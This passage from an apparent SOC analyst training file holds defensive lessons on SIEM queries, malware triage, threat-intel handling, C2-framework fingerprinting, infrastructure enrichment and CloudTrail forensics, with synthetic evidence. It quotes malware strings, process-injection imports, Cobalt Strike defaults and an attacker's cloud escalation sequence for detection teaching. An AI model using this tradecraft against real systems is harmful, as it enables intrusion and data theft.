| where first_seen < _time

# KQL (Sentinel):
SigninLogs
| where TimeGenerated > ago(30d)
| summarize first_seen=min(TimeGenerated),
    countries=dcount(Location.Country),
    all_countries=make_set(Location.Country) by UserId
| where countries > 1
| join kind=inner (
    AuditLogs
    | where TimeGenerated > ago(30d)
    | summarize ops=count() by OperationName, UserId
  ) on UserId
| where TimeGenerated > first_seen

# THE PATTERN (language-independent):
# 1. per-entity aggregation with min(time) + set(country)
# 2. filter to genuinely-new values
# 3. join to the FOLLOW-ON activity, constrained by time order`,
        fields: [
          { name: 'min(_time)/first_seen', meaning: 'first-seen logic: the aggregation that anchors novelty claims' },
          { name: 'dc()/dcount()', meaning: 'distinct counts that trigger the "changed" condition' },
          { name: 'time-ordered join', meaning: 'the L2 signature move: correlation that respects causality (activity AFTER the anomaly)' },
        ],
        proves: 'The pattern-then-syntax method: one investigation logic, two languages, auditable in both',
        doesNotProve: 'That new-country is malicious — the query finds the cohort; the analyst assesses it (the L1 baseline lesson, applied at scale)',
        correlateWith: ['per-user enrichment (role, travel, VPN history)', 'the follow-on operations the join surfaces'],
      },
      {
        label: 'The sequence pattern — event A then B within a window', source: 'SIEM queries (synthetic training data)',
        kind: 'query',
        content: `# CASE QUESTION: which accounts had a failed MFA push,
# then a SUCCESSFUL sign-in within 5 minutes? (fatigue wins)

# SPL — event sequencing via streamstats:
index=signin earliest=-7d
| sort user, _time
| streamstats window=10 current=f
    latest(eval(eventtype=="mfa_failure")) as recent_fail
    by user
| where eventtype=="signin_success"
    AND isnotnull(recent_fail)
    AND (_time - recent_fail) <= 300

# KQL — the same logic with row-window functions:
SigninLogs
| where TimeGenerated > ago(7d)
| sort by UserId asc, TimeGenerated asc
| serialize
| extend prev_fail = iff(
    MfaStatus == "Failure",
    TimeGenerated, datetime(null))
| fill_down prev_fail
| where ResultType == 0 and MfaStatus == "Success"
    and isnotnull(prev_fail)
    and (TimeGenerated - prev_fail) <= 5m

# OUTPUT (synthetic): 3 accounts, each with a burst of denied
# pushes then one success — the fatigue-win cohort the case
# needed, found by pattern instead of by reading every logon.`,
        fields: [
          { name: 'streamstats / serialize + fill_down', meaning: 'the sequencing tools: prior-events state available at each row — how A-then-B gets expressed' },
          { name: 'the 300s/5m window', meaning: 'the time coupling: causality needs a horizon; state it and defend it' },
          { name: 'the cohort output', meaning: 'queries that output ACCOUNTS (cohorts) power scoping; queries that output events power reading' },
        ],
        proves: 'Event-sequencing expressed in both languages — the pattern behind fatigue-wins, exploit-then-execute, and consent-then-access',
        doesNotProve: 'That every sequenced match is the attack — windows over-match; the output is a high-value queue for assessment, not a verdict list',
        correlateWith: ['the per-account details behind each cohort row', 'ASN/geography enrichment on the success events'],
      },
    ],
    interview: [
      'Write the logic for "first time each account used a new country" — pattern first, then either language.',
      'Why does event sequencing need an explicit time window, and what happens when it is too generous?',
      'How do you keep queries reviewable when they join four sources?',
    ],
    refs: [
      { label: 'Splunk Search Reference — stats, streamstats, join (docs.splunk.com)', note: 'the SPL sequencing and aggregation semantics' },
      { label: 'Microsoft Learn — KQL for Sentinel (summarize, join, row-window functions)', note: 'the KQL counterparts' },
    ],
    summary: {
      keyPoints: [
        'L2 query craft: first-seen, sequencing, cohort and join patterns — learned as patterns, expressed per language.',
        'Time-ordered joins respect causality: activity AFTER the anomaly, within a stated window.',
        'Queries output cohorts for scoping; reading individual events is the follow-up, not the method.',
        'Staged, named, auditable queries — each step checkable, results sanity-checked before composition.',
      ],
      next: 'Next: malware triage and families at L2 depth — from "something malicious ran" to family, capability and campaign context.',
    },
  },

  'l2-06': {
    intro: 'L1 recognizes malware families; L2 triages the actual sample: what is it, what does it do, what does it need, and what campaign does it belong to. You are not becoming a reverse engineer — you are becoming the analyst who extracts operational value (capabilities, IOCs, config, family) from sandbox runs, strings, and basic static work, and who knows when to escalate to full RE. The on-shift problem: turn an unknown binary into case-driving intelligence within the shift.',
    prereqs: ['l1-22', 'l1-26'],
    baseline: [
      { context: 'Static triage findings', normal: 'Strings, imports and resources consistent with the claimed file type and purpose', suspicious: 'Embedded URLs/IPs, encoded blobs, anti-VM strings, PDB paths, unexpected section entropy — the map of what to look for next', note: 'Static triage directs, dynamic detonation confirms: the two are stages, not alternatives' },
      { context: 'Sandbox behavior vs family intel', normal: 'Observed behavior matching published family descriptions: same chain, same network patterns', suspicious: 'Partial matches: the loader matches a known family, the payload does not — staged tooling means family identification happens per stage', note: 'Identify each STAGE separately: dropper/loader/payload are different software with different families and different IOCs' },
      { context: 'Escalation to full RE', normal: 'L2 triage produces config, IOCs and family; full RE reserved for novel/impactful samples', suspicious: 'L2 spending days reversing what a config extractor produces in minutes; or skipping config extraction entirely on a credential-stealer case', note: 'Config extraction is usually the highest-value, lowest-effort RE task — automated tooling covers most known families' },
    ],
    evidence: [
      {
        label: 'A triage report that drives the case', source: 'L2 triage worklog (synthetic training data)',
        kind: 'forensic',
        content: `SAMPLE: s2.png (from INC-2262; 41 KB; PE32 despite ext)
TRIAGE (sandbox + strings + config extraction, synthetic):

1. TYPE/FAMILY: PE32 DLL, loader matching public reporting for
   "ExampleLoader" v2 (behavior + PDB string + campaign domain
   naming convention match; confidence MODERATE-HIGH)
2. CONFIG (extracted, automated): C2 203.0.113.99:443,
   backup 198.51.100.20:80, campaign id H3x0R, sleep 720s
   (matches the observed 12-min cycle EXACTLY — corroborating)
3. CAPABILITIES (observed): shellcode injection into rundll32,
   file upload/download, screenshot, arbitrary command exec
4. PERSISTENCE: none self-installed (relies on stager)
5. NEW IOCs: config backup C2 + campaign id format
6. DETECTION INPUTS: rundll32 loading from Public paths with
   exported StartW entry; 720s sleep fingerprint

CASE IMPACT: the 12-minute beaconing = configured sleep,
not network chance — timing analysis now has ground truth.
Backup C2 198.51.100.20 now hunted estate-wide (1 more hit:
sales-wks-21 — SCOPE EXPANSION).

NOT DONE (deliberate): full RE of the injected shellcode —
capability list sufficient for response decisions; escalate
to RE only if attribution or recovery requires it.`,
        fields: [
          { name: 'CONFIG extracted', meaning: 'the highest-value triage output: C2s, timers, campaign ids — ground truth for correlating observed behavior' },
          { name: 'sleep 720s correlation', meaning: 'config ↔ observed-behavior match: the moment triage converts a hypothesis into established fact' },
          { name: 'SCOPE EXPANSION line', meaning: 'triage output immediately driving hunting: the backup C2 found a second victim' },
          { name: 'NOT DONE (deliberately)', meaning: 'the scope discipline: RE is expensive; response decisions did not need it' },
        ],
        proves: 'L2 triage converting an opaque binary into family, config, capabilities, IOCs and scope — inside one shift',
        doesNotProve: 'Authorship or full capability edge cases — those are RE/CTI work; the report says where the line was drawn and why',
        correlateWith: ['the observed beacon timing (corroboration)', 'estate-wide hunt on the backup C2', 'published family reporting'],
      },
      {
        label: 'Strings and structure — the static first pass', source: 'Static analysis session (synthetic training data)',
        kind: 'forensic',
        content: `# First-pass static on the same sample (before detonation):

STRINGS (filtered, meaningful):
  "Software\\Microsoft\\Windows\\CurrentVersion\\Run"   <- persistence ref
  "cmd.exe /c %s"                                      <- exec helper
  "%APPDATA%\\Microsoft\\\\"                            <- drop path
  "api.ipify-example.net"                              <- IP check service
  "H3x0R"                                              <- campaign tag
  UTF-16: "\\Device\\Null", "rundll32.exe"

IMPORTS (interesting subset):
  VirtualAllocEx, WriteProcessMemory, CreateRemoteThread  <- injection set
  InternetOpenA, HttpSendRequestA                        <- native HTTP
  IsDebuggerPresent, CheckRemoteDebuggerPresent          <- anti-analysis

SECTIONS: .text normal, .rsrc contains 12 KB high-entropy
  blob (embedded payload, encrypted — detonation or manual
  unpack required to see inside)

TRIAGE DIRECTIVES from this pass:
 1. detonate WITH network simulation (the ipify check wants
    egress; give it a fake answer to proceed the chain)
 2. watch for rundll32 injection specifically (imports said so)
 3. expect a Run-key attempt (string said so; EDR blocked it
    live — already corroborated)
 4. the .rsrc blob is stage 2 — if config extraction fails,
    that is why (encrypted stage)`,
        fields: [
          { name: 'injection import set', meaning: 'VirtualAllocEx + WriteProcessMemory + CreateRemoteThread: the capability claim before any behavior ran' },
          { name: 'anti-analysis imports', meaning: 'explains a possible clean sandbox: the sample looks before it leaps' },
          { name: 'high-entropy .rsrc blob', meaning: 'embedded encrypted stage: detonation or unpacking required — sets expectations for the dynamic pass' },
          { name: 'TRIAGE DIRECTIVES', meaning: 'static output as instructions for dynamic: each finding becomes a watch-item' },
        ],
        proves: 'The static-then-dynamic method: strings/imports/sections direct the detonation instead of replacing it',
        doesNotProve: 'Behavior — imports show capability, not action; "can inject" is not "did inject" until the sandbox or live events say so',
        correlateWith: ['sandbox run (next stage)', 'live Sysmon chain (ground truth)', 'family reporting for the import/string set'],
      },
    ],
    interview: [
      'What does L2 malware triage produce, and what does it deliberately leave to full RE?',
      'Why does config extraction often matter more than deep code analysis for response decisions?',
      'Static imports show injection capability. What does that prove and not prove?',
    ],
    refs: [
      { label: 'MITRE ATT&CK malware and procedure references; vendor malware analysis reports (public families)', note: 'family behavior baselines for comparison' },
      { label: 'Practical Malware Analysis (Sikorski & Honig) — the foundational static/dynamic methodology', note: 'the standard text for the triage tier this lesson trains' },
    ],
    summary: {
      keyPoints: [
        'Triage stages: static (strings/imports/sections) directs dynamic (detonation); both produce the report.',
        'Config extraction is the highest-value/lowest-effort RE task: C2s, timers, campaign ids — ground truth for correlation.',
        'Identify each stage separately (dropper/loader/payload); families and IOCs differ per stage.',
        'Triage output drives scope (new C2s hunted estate-wide); full RE is a scoped decision, not a default.',
      ],
      next: 'Next: threat intelligence operations — consuming, validating and operationalizing intel as an L2 workflow.',
    },
  },

  'l2-05': {
    intro: 'L2 does not just read threat intel; it operates on it: validating incoming indicators against your estate, enriching cases with external reporting, and feeding your observations back to the intelligence cycle. The on-shift problem: turn a vendor report or an ISAC flash into concrete hunts and detections — and turn your case artifacts into intelligence others can use — with confidence language that survives scrutiny.',
    prereqs: ['l1-25', 'l2-04'],
    baseline: [
      { context: 'Incoming report handling', normal: 'Reports triaged for relevance (your stack, your region, your sector), requirements-based consumption', suspicious: 'Every report generating equal panic; indicator-blocking without relevance assessment; reports read but never actioned', note: 'The PIR discipline from CTI: consume against priorities; a report about a platform you do not run is background, not action' },
      { context: 'Indicator application', normal: 'New IOCs hunted against retained telemetry (past coverage) and deployed as detections (future coverage)', suspicious: 'IOCs blocked on reputation alone with no hunting; or hunting only forward and never retro-searching history', note: 'Retro-search is the force multiplier: a 6-month-old indicator searched against 6 months of telemetry multiplies every report\'s value' },
      { context: 'Confidence language', normal: 'Assessments carry stated confidence and sourcing (single report vs corroborated vs observed-in-estate)', suspicious: 'Vendor verdicts repeated as facts; "APT-linked" without the underlying basis; low-confidence IOCs treated as block-worthy', note: 'Separate what the source said, what you corroborated, and what you assess — three different claims at three confidences' },
    ],
    evidence: [
      {
        label: 'A report-to-action workflow', source: 'Case worklog (synthetic training data)',
        kind: 'other',
        content: `INPUT: vendor flash report — "ExampleLoader campaign
targeting finance sector; IOCs attached; TTPs mapped"

STEP 1 — RELEVANCE (against PIRs):
  finance sector: YES. Loader family seen in estate (INC-2262):
  YES. -> HIGH relevance; proceed to action.

STEP 2 — VALIDATE:
  Report IOCs cross-checked against estate telemetry:
  203.0.113.99: already known (our case — we were AHEAD of
    the report; our IOCs contributed via the ISAC).
  198.51.100.44: NEW — retro-search 90d retained telemetry:
    2 hits (mail-server egress, Mar 08, 400 KB) -> NEW CASE.
  domain set: no hits.

STEP 3 — ACTION:
  New IOCs -> detection backlog (with our case context
    attached — campaign linkage strengthens both).
  TTP deltas (report documents Run-key variant we have not
    seen) -> detection coverage check -> gap found -> DET-91.
  Retro-search hits -> case opened, scoped to mail-server.

STEP 4 — FEED BACK:
  Our config-extracted campaign id (H3x0R) + backup C2 sent
  to the ISAC with TLP:AMBER — our observations enrich the
  next consumer's version of this same report.`,
        fields: [
          { name: 'STEP 1 relevance', meaning: 'PIR-based triage: the same report is action or background depending on the consumer\'s requirements' },
          { name: 'retro-search (90d)', meaning: 'the multiplier: past telemetry × new indicators = previously-invisible cases' },
          { name: 'TTP deltas → DET-91', meaning: 'reports as detection-coverage tests: each new TTP variant is a gap-check' },
          { name: 'STEP 4 feed back', meaning: 'the cycle closes: your case artifacts become the next report\'s enrichment' },
        ],
        proves: 'Intelligence as an operational loop: consume → validate → act → contribute',
        doesNotProve: 'That vendor IOCs are accurate — validation against YOUR telemetry is the step that converts their claim into your fact',
        correlateWith: ['the ISAC sharing agreement (TLP rules)', 'detection backlog', 'the retro-search results'],
      },
      {
        label: 'Confidence language — three claims kept separate', source: 'Case documentation (synthetic training data)',
        kind: 'other',
        content: `ASSESSMENT PARAGRAPH (model answer):

"The infrastructure (203.0.113.99) matches ExampleLoader
campaign infrastructure per Vendor A reporting (single source,
vendor-attributed, confidence in their claim: MODERATE).
We independently observed the domain-registration pattern
(7-day-old lookalike) consistent with that reporting (our
observation, corroborating but weak). Based on our own case
evidence (config campaign-id match), we ASSESS with HIGH
confidence that the INC-2262 intrusion used this campaign's
tooling. We do NOT assess attribution: no evidence in our
collection addresses the actor behind the campaign."

WHAT THIS PARAGRAPH DOES:
- separates the vendor's claim (moderate, theirs)
- from our corroboration (weak, ours)
- from our assessment (high, tooling only)
- from an explicit non-claim (attribution: not addressed)

Each confidence is earned by a different evidence base —
mixing them is how reports become folklore.`,
        fields: [
          { name: 'vendor-attributed MODERATE', meaning: 'their claim, their confidence — quoted, not adopted' },
          { name: 'our observation, corroborating but weak', meaning: 'independent evidence that agrees, weighted honestly for what it is' },
          { name: 'explicit non-claim', meaning: 'the attribution boundary stated BEFORE anyone asks — the paragraph ends where the evidence does' },
        ],
        proves: 'Assessment writing that distinguishes source-claims, corroboration and own-judgment with separate confidences',
        doesNotProve: 'Anything beyond what it says — that restraint IS the product; it is what makes the paragraph usable downstream',
        correlateWith: ['the vendor report (its own sourcing)', 'our case evidence', 'ISAC community corroboration if available'],
      },
    ],
    interview: [
      'A vendor flash arrives with IOCs. Walk me through your report-to-action workflow.',
      'Why is retro-searching retained telemetry the highest-value step in intel consumption?',
      'Write me the shape of a good assessment paragraph: what three claim types must stay separate?',
    ],
    refs: [
      { label: 'FIRST — Traffic Light Protocol (TLP) 2.0', note: 'the sharing rules every exchange in this workflow operates under' },
      { label: 'Richards Heuer — structured analytic techniques; ICD 203 analytic standards (public US IC doctrine)', note: 'confidence language and source-claim separation, from the tradecraft source' },
    ],
    summary: {
      keyPoints: [
        'Operate the loop: relevance (PIR) → validate (retro-search) → act (detections + cases) → feed back (shared enrichment).',
        'Retro-search multiplies every report: new indicators × retained telemetry = new cases.',
        'TTP deltas in reports are coverage tests — each is a detection-gap check.',
        'Confidence discipline: vendor claims, own corroboration and own assessments stay separate, each earned by its evidence.',
      ],
      next: 'Next: C2 frameworks and post-exploitation tooling — recognizing Cobalt Strike, Sliver and friends from their traffic and artifacts.',
    },
  },

  'l2-22': {
    intro: 'The post-exploitation frameworks — Cobalt Strike, Sliver, Metasploit, and the red-team-adjacent tooling sold and leaked into criminal hands — define the shape of modern intrusions. Their defaults, their Malleable profiles, their artifacts: knowing them means recognizing an intrusion\'s toolkit from its first packets and processes. The on-shift problem: identify the framework from beacon behavior, process artifacts and metadata, and understand what identification buys you (detection patterns, capability expectations, published countermeasures).',
    prereqs: ['l2-06', 'l2-03'],
    baseline: [
      { context: 'Beacon-shaped traffic', normal: 'Business and update traffic: named destinations, variable timing, human-shaped bursts', suspicious: 'Framework defaults unchanged: sleep/jitter patterns in round numbers, URI conventions (fixed 4-char paths), consistent GET+POST pairs, default User-Agents', note: 'Defaults are a gift — most operators change few of them; every unchanged default is a detection surface' },
      { context: 'Process artifacts', normal: 'Signed binaries loading their own dependencies from their own directories', suspicious: 'Default reflective-loading process names (rundll32 with no DLL argument), spawn-and-sacrifice patterns ( processes for injection), named pipes with framework conventions', note: 'Named-pipe names, PE metadata (compile timestamps, PDB paths) and injection patterns often identify the framework AND the operator\'s care level' },
      { context: 'Tool identification confidence', normal: 'Framework identified from converging evidence: traffic shape + process artifacts + memory indicators', suspicious: 'A single weak signal (one URI pattern) promoted to "Cobalt Strike confirmed" — overclaiming that corrupts the case narrative', note: 'State identification with its evidence basis; "consistent with" and "confirmed" are different rungs on the same ladder' },
    ],
    evidence: [
      {
        label: 'A framework fingerprint, assembled from three layers', source: 'Case worklog (synthetic training data)',
        kind: 'other',
        content: `LAYER 1 — TRAFFIC (Zeek + pcap):
  GET /api4/W8dN  (4-char random path, per-request)
  POST /api4/submit  (paired submission)
  default User-Agent: "Mozilla/4.0 (compatible; MSIE 6.0;
  Windows NT 5.1)" — 20+ years old; no modern estate sends it
  sleep pattern: 60s ± 10% jitter, round numbers = defaults

LAYER 2 — PROCESS (EDR/Sysmon):
  rundll32.exe with NO command-line arguments appearing
  post-exploitation (reflective loader default)
  a sacrificial process spawned, injected, terminated —
  spawn-and-inject pattern
  named pipe found in memory: msagent_##  (convention)

LAYER 3 — MEMORY (from the acquired image):
  beacon config recovered (this is the confirmation layer):
  sleep 60, jitter 10%, C2 staging 203.0.113.99, watermark
  305419896 (0x12345678 — DEFAULT, unchanged), Malleable
  profile: fake-browser-profile (public)

ASSESSMENT: post-exploitation framework consistent with
Cobalt Strike-class tooling, DEFAULT configuration (watermark,
UA, pipe conventions unchanged) — HIGH confidence from
convergence; memory config = confirmation grade.

OPERATIONAL VALUE of the identification:
 1. published detection content exists for these defaults —
    imported to the backlog immediately
 2. capability expectations set (this class of tool = full
    post-exploitation: cred harvest, lateral, exfil)
 3. DEFAULT-config operators = lower-skill actor hypothesis
    (shapes response posture) — an ASSESSMENT, clearly labeled`,
        fields: [
          { name: 'LAYER 1 defaults (UA, 4-char URIs)', meaning: 'traffic-layer fingerprints: unchanged defaults visible without any endpoint access' },
          { name: 'LAYER 2 (argless rundll32, msagent pipe)', meaning: 'process-layer conventions: the framework\'s loader behavior and pipe naming' },
          { name: 'watermark 0x12345678', meaning: 'the famous unchanged default — a near-signature when present' },
          { name: 'OPERATIONAL VALUE list', meaning: 'why identification matters: detections, capability expectations, actor-skill inference — each labeled by confidence' },
        ],
        proves: 'Layered identification from traffic → process → memory, with confidence escalating as evidence converges',
        doesNotProve: 'Who operates it — framework ≠ actor; the skill inference is explicitly an assessment, not a finding',
        correlateWith: ['published detection content for the framework', 'memory image artifacts', 'the Malleable profile (public set → campaign linkage)'],
      },
      {
        label: 'Malleable profiles — the operator\'s costume, and its seams', source: 'Network + memory analysis (synthetic training data)',
        kind: 'pcap',
        content: `# The same class of tooling, DRESSED (synthetic comparison):

TRAFFIC AS SEEN:
  GET /search?q=weather+forecast HTTP/1.1
  Cookie: SESSIONID=AbCdEf...  (looks like a search session)
  Host: search-metrics-example.net
  -> profile mimics web-search traffic

WHY IT STILL READS AS A FRAMEWORK BEACON (the seams):
 1. timing: 60s±jitter under the costume — business search
    traffic is bursty-human, not metronomic
 2. sizing: GET ~fixed small; POST payloads EXACTLY sized to
    encrypted task chunks — search sessions do not POST
    128/256/512-byte bodies after each GET
 3. metadata (memory): the Malleable profile itself recovered
    from the beacon config — the costume is documented in the
    wearing

LESSON: profiles change APPEARANCE, not BEHAVIOR — shape
(timing, size patterns, GET/POST structure) survives the
costume. Detect the shape, not the clothes.`,
        fields: [
          { name: 'the costume (search-like URIs)', meaning: 'Malleable profiles restyle the channel to blend with expected web traffic' },
          { name: 'the seams (timing/sizing)', meaning: 'metronomic timing and structured body sizes betray the machine underneath the clothes' },
          { name: 'LESSON line', meaning: 'the detection philosophy this teaches: behavioral shape over signature surface' },
        ],
        proves: 'Why dressed C2 remains detectable: profiles restyle surface, not rhythm or structure',
        doesNotProve: 'That shape-detection catches everything — patient operators with humanized timing exist; this lowers, not eliminates, the floor',
        correlateWith: ['memory-recovered profile (the definitive seam)', 'JA3-class fingerprints for the stack', 'timing analytics over 24h+ windows'],
      },
    ],
    interview: [
      'Name three Cobalt Strike-class defaults and the layer each is visible at.',
      'What does a Malleable profile change, and what does it fail to change? What does that mean for detection?',
      'Why is "consistent with framework X" different from "confirmed framework X" — what evidence promotes one to the other?',
    ],
    refs: [
      { label: 'Cobalt Strike / Fortra documentation and public threat research on framework defaults (vendor and research publications)', note: 'the default behaviors and detection guidance, publicly documented' },
      { label: ' BishopFox Sliver documentation and public adversary-emulation references', note: 'the modern open-source counterpart\'s artifacts' },
    ],
    summary: {
      keyPoints: [
        'Frameworks fingerprint in layers: traffic defaults → process conventions → memory config; confidence escalates with convergence.',
        'Unchanged defaults (watermarks, UAs, pipes, URIs) are detection gifts — most operators change few.',
        'Malleable profiles restyle the surface, not the shape: metronomic timing and structured sizes survive the costume.',
        'Framework identification sets capability expectations and imports published countermeasures; it never identifies the actor.',
      ],
      next: 'Next: attacker infrastructure — domains, IPs, proxies and the ASN view that turns indicators into hosting stories.',
    },
  },

  'l2-23': {
    intro: 'Indicators point at infrastructure; understanding infrastructure turns them into stories — who hosts what, on what network, behind which front, renewed when. L2 investigators read domains, IPs, ASN relationships, CDN/proxy layers and registration data to cluster activity, predict adversary resources and judge the reliability of every pivot. The on-shift problem: enrich an indicator into its hosting context, and reason honestly about what shared infrastructure does to attribution.',
    prereqs: ['l1-25', 'l2-05'],
    baseline: [
      { context: 'Domain age and registration', normal: 'Established domains with consistent registrant history; corporate domains with corporate registrars', suspicious: 'Days-old lookalikes behind privacy proxies at bulk-tolerant registrars — BUT also legitimate startups on fresh domains', note: 'Age + naming pattern + registrar class together; no single registration fact is a verdict' },
      { context: 'IP/ASN relationships', normal: 'Content on CDNs and major clouds (shared by design, attribution-weak); dedicated hosting for dedicated services', suspicious: 'Dedicated VPS in abuse-tolerant networks hosting only malware-looking domains; bulletproof-hosting ASNs from intel lists', note: 'Shared infrastructure (CDNs, big cloud) makes IP→actor attribution structurally weak — the honest limit baked into every pivot' },
      { context: 'Proxy/fronting layers', normal: 'CDNs and WAFs fronting legitimate services; corporate egress via defined proxies', suspicious: 'Domain fronting-style flows (SNI ≠ Host), open proxies chained for infrastructure hiding, fast-flux domains rotating resolution', note: 'When fronts are in play, the VISIBLE destination is deliberately not the REAL one — every conclusion must say which one it addresses' },
    ],
    evidence: [
      {
        label: 'An indicator\'s hosting story, told in layers', source: 'Infrastructure enrichment worklog (synthetic training data)',
        kind: 'other',
        content: `INDICATOR: cdn-stats-example.net (from INC-2262)

LAYER 1 — RESOLUTION (passive DNS, history):
  Current: 203.0.113.99 (first resolved 6 days ago)
  Historical: 14 domains on this IP over 90 days (shared)

LAYER 2 — THE IP'S NEIGHBORHOOD:
  203.0.113.99 belongs to a small VPS provider (ASN 64512-class,
  synthetic) with an abuse-tolerant reputation
  Other domains on it (passive DNS): 2 flagged publicly as
  phishing in the last 30 days; the rest unnamed/low-rep

LAYER 3 — REGISTRATION (RDAP):
  cdn-stats-example.net: registered 7 days ago, privacy proxy,
  registrar known for bulk registrations with minimal vetting
  Name pattern: {tech-word}-{metrics/stats}-example.net
  -> SIBLINGS with same pattern, same registrar, same proxy:
     metrics-sync-example.net (4 days old, resolves to
     198.51.100.44 — the backup C2 from our config extraction)

LAYER 4 — SYNTHESIS (the story):
  One operator registers throwaway lookalike domains in the
  same pattern, on the same registrar, hosting on the same
  two-net VPS neighborhood, ~weekly. The infrastructure is
  DISPOSABLE but the PATTERN is stable. Detection follows the
  pattern (registrar+proxy+naming), not the individual domain.

ATTRIBUTION HONESTY: shared VPS + privacy proxy = actor-level
attribution from infrastructure alone: NOT SUPPORTED. The
pattern is attributable to A campaign, not to WHO runs it.`,
        fields: [
          { name: 'LAYER 1-4 progression', meaning: 'resolution → neighborhood → registration → synthesis: each layer answers a different question' },
          { name: 'sibling discovery', meaning: 'the pivot that found the backup C2: naming patterns + registrar + proxy as cluster keys' },
          { name: 'pattern over indicator', meaning: 'disposable infrastructure, stable patterns: detections hunt the PATTERN because indicators rot' },
          { name: 'ATTRIBUTION HONESTY', meaning: 'the structural limit stated: shared hosting defeats actor attribution; campaign attribution stands' },
        ],
        proves: 'Infrastructure analysis producing clustered adversary resources and pattern-based detection strategy',
        doesNotProve: 'Actor identity — the layers stop at campaign; saying so explicitly is part of the product',
        correlateWith: ['config-extracted C2s (ground truth anchors)', 'the registrar/abuse-report path (takedown option)', 'CTI for deeper campaign work'],
      },
      {
        label: 'The shared-infrastructure trap', source: 'Case review note (synthetic training data)',
        kind: 'other',
        content: `REVIEW FINDING (from a peer case, anonymized, synthetic):

CASE A (Mar 02): analyst observed connections to
198.51.100.7. Lookup: "malicious IP" per one vendor.
Ticket: "connection to known-malicious infrastructure".

REALITY, established on re-review:
  198.51.100.7 is an egress node of a commercial CDN/proxy
  (shared by ~40,000 domains including mainstream SaaS).
  The connection was the corporate sync client fetching a
  marketing asset through that CDN.

WHAT THE ORIGINAL ANALYST DID WRONG (process, not person):
  1. accepted a vendor badge as a fact about the IP's role
  2. skipped the shared-hosting check (what ELSE resolves
     there? what is the ASN?)
  3. wrote "known-malicious" (a claim) instead of "flagged by
     vendor X" (a fact about the vendor's opinion)

THE RULE THIS TEACHES: an IP is an address, not an actor.
Shared platforms (CDNs, big cloud, open proxies) make the
IP-level attribution structurally weak — check the ASN and
the resolution neighborhood BEFORE writing the claim.`,
        fields: [
          { name: 'the vendor badge accepted as fact', meaning: 'the root error: reputation describes history, and shared history is not individual guilt' },
          { name: 'the skipped checks', meaning: 'the two lookups (neighborhood, ASN) that would have changed the ticket' },
          { name: 'claim vs fact-about-opinion phrasing', meaning: 'language discipline: "flagged by X" preserves the truth; "malicious" overstates it' },
        ],
        proves: 'Why infrastructure context is mandatory before any IP-based claim — the process lesson',
        doesNotProve: 'That all vendor flags on shared infra are wrong — they are WEAK, and weakness is the actionable property',
        correlateWith: ['ASN registration data', 'passive DNS neighborhood', 'the actual client process (endpoint-side truth)'],
      },
    ],
    interview: [
      'Walk me through enriching a suspicious domain into its hosting story — the layers and the questions.',
      'Why does shared infrastructure (CDNs, big cloud) break IP-level attribution, and what claim CAN you still make?',
      'How do naming patterns, registrar class and privacy proxies function as cluster keys?',
    ],
    refs: [
      { label: 'RFC 9022 (RDAP) and WHOIS ecosystem documentation — registration data semantics', note: 'the registration-layer sources and their limits' },
      { label: 'Team Cymru / IP-to-ASN public services and passive DNS research literature', note: 'the neighborhood-analysis tooling this lesson\'s workflow uses' },
    ],
    summary: {
      keyPoints: [
        'Enrich in layers: resolution → neighborhood → registration → synthesis; each answers a different question.',
        'Shared infrastructure (CDN, cloud, proxies) makes IP→actor attribution structurally weak — check ASN and neighborhood before claims.',
        'Disposable infrastructure, stable patterns: hunt registrar+proxy+naming clusters, not individual domains.',
        'Write vendor opinions AS vendor opinions ("flagged by X"), never as facts about the target.',
      ],
      next: 'Next: cloud security monitoring — taking these investigation skills into the identity-and-API world of cloud estates.',
    },
  },

  'l2-08': {
    intro: 'Cloud intrusions rewrite the evidence map: no packet taps, no host agents on SaaS, and the log that matters is an API audit trail you must enable (and pay for) before the incident. L2 investigators must know which log answers which question per platform, the retention traps, and how identity-centric these cases are. The on-shift problem: given a cloud alert, find the right log, read the actor-context fields (who, from where, via what), and reconstruct control-plane actions from audit events.',
    prereqs: ['l2-12', 'l2-07'],
    baseline: [
      { context: 'Cloud audit log coverage', normal: 'Control-plane audit (CloudTrail/Activity/sign-in) on by default with export to retained storage', suspicious: 'Data-plane events (S3 object access, mailbox reads) never enabled — the "did they read the data" question unanswerable at the worst moment', note: 'Coverage decisions are made in peacetime: the first check in any cloud case is what was actually being recorded' },
      { context: 'API-call baselines', normal: 'CI/CD systems, IaC deployments and operators producing regular, attributable API patterns', suspicious: 'Human-shaped console calls on service-principal-typical actions; access-key usage from compute that should use roles; first-seen regions', note: 'Cloud authentication carries actor TYPE (user vs role vs service principal) — the type-vs-context mismatch is a primary signal' },
      { context: 'Retention and export', normal: 'Provider audit retained 90+ days OR exported to storage you control', suspicious: 'Reliance on provider-default retention (30-90 days) during a long-dwell investigation — evidence expiring mid-case', note: 'Export-first is the cloud IR rule: pull relevant windows to immutable storage the moment a case opens' },
    ],
    evidence: [
      {
        label: 'CloudTrail — a control-plane intrusion in audit events', source: 'AWS CloudTrail (synthetic training data)',
        kind: 'cloudtrail',
        content: `# Excerpt, management events (synthetic):

14:02:11  AssumeRole            userIdentity: {type: IAMUser,
          principalId: ...:ci-deploy, arn: ...ci-deploy}
          source: 203.0.113.30 (CI egress — expected)
14:41:57  ConsoleLogin          userIdentity: {type: IAMUser,
          principalId: ...:ci-deploy}
          source: 198.51.100.77 (residential ASN — WRONG for
          a CI identity; console login for a machine identity)
          responseElements: Success
14:42:03  CreateAccessKey       userIdentity: ci-deploy
          (a NEW long-term credential minted)
14:42:31  AttachUserPolicy      policy: AdministratorAccess
          target: ci-deploy
14:44:02  RunInstances          image: standard AMI,
          2 instances, region us-east-1 (first-seen for this
          account's normal pattern)
14:52:19  DescribeBuckets / ListBuckets (recon-shaped)
15:01:44  GetObject             bucket: finance-backups
          x9,400 objects over 40 min (from the new instances)

READING:
- A CI-only identity logged into the CONSOLE from a RESIDENTIAL
  ASN — type/context mismatch at 14:41 is the pivot moment.
- The classic post-access sequence: mint keys → attach admin →
  spawn compute → enumerate → read data.
- GetObject volume = the impact question answered by data-plane
  events (present here because this account HAD data events on).`,
        fields: [
          { name: 'userIdentity.type', meaning: 'the actor class (IAMUser/AssumedRole/etc.) — cloud\'s gift to investigators: type-vs-context mismatch is cheap signal' },
          { name: 'ConsoleLogin from residential ASN for ci-deploy', meaning: 'machine identity behaving like a human from a home network: the anomaly in one line' },
          { name: 'CreateAccessKey + AttachUserPolicy', meaning: 'credential minting + privilege attachment: the persistence-and-escalation pair' },
          { name: 'GetObject volume', meaning: 'the impact measurement — only visible because data events were enabled (the peacetime decision)' },
        ],
        proves: 'Control-plane reconstruction of a cloud intrusion from audit events: entry, escalation, staging, impact',
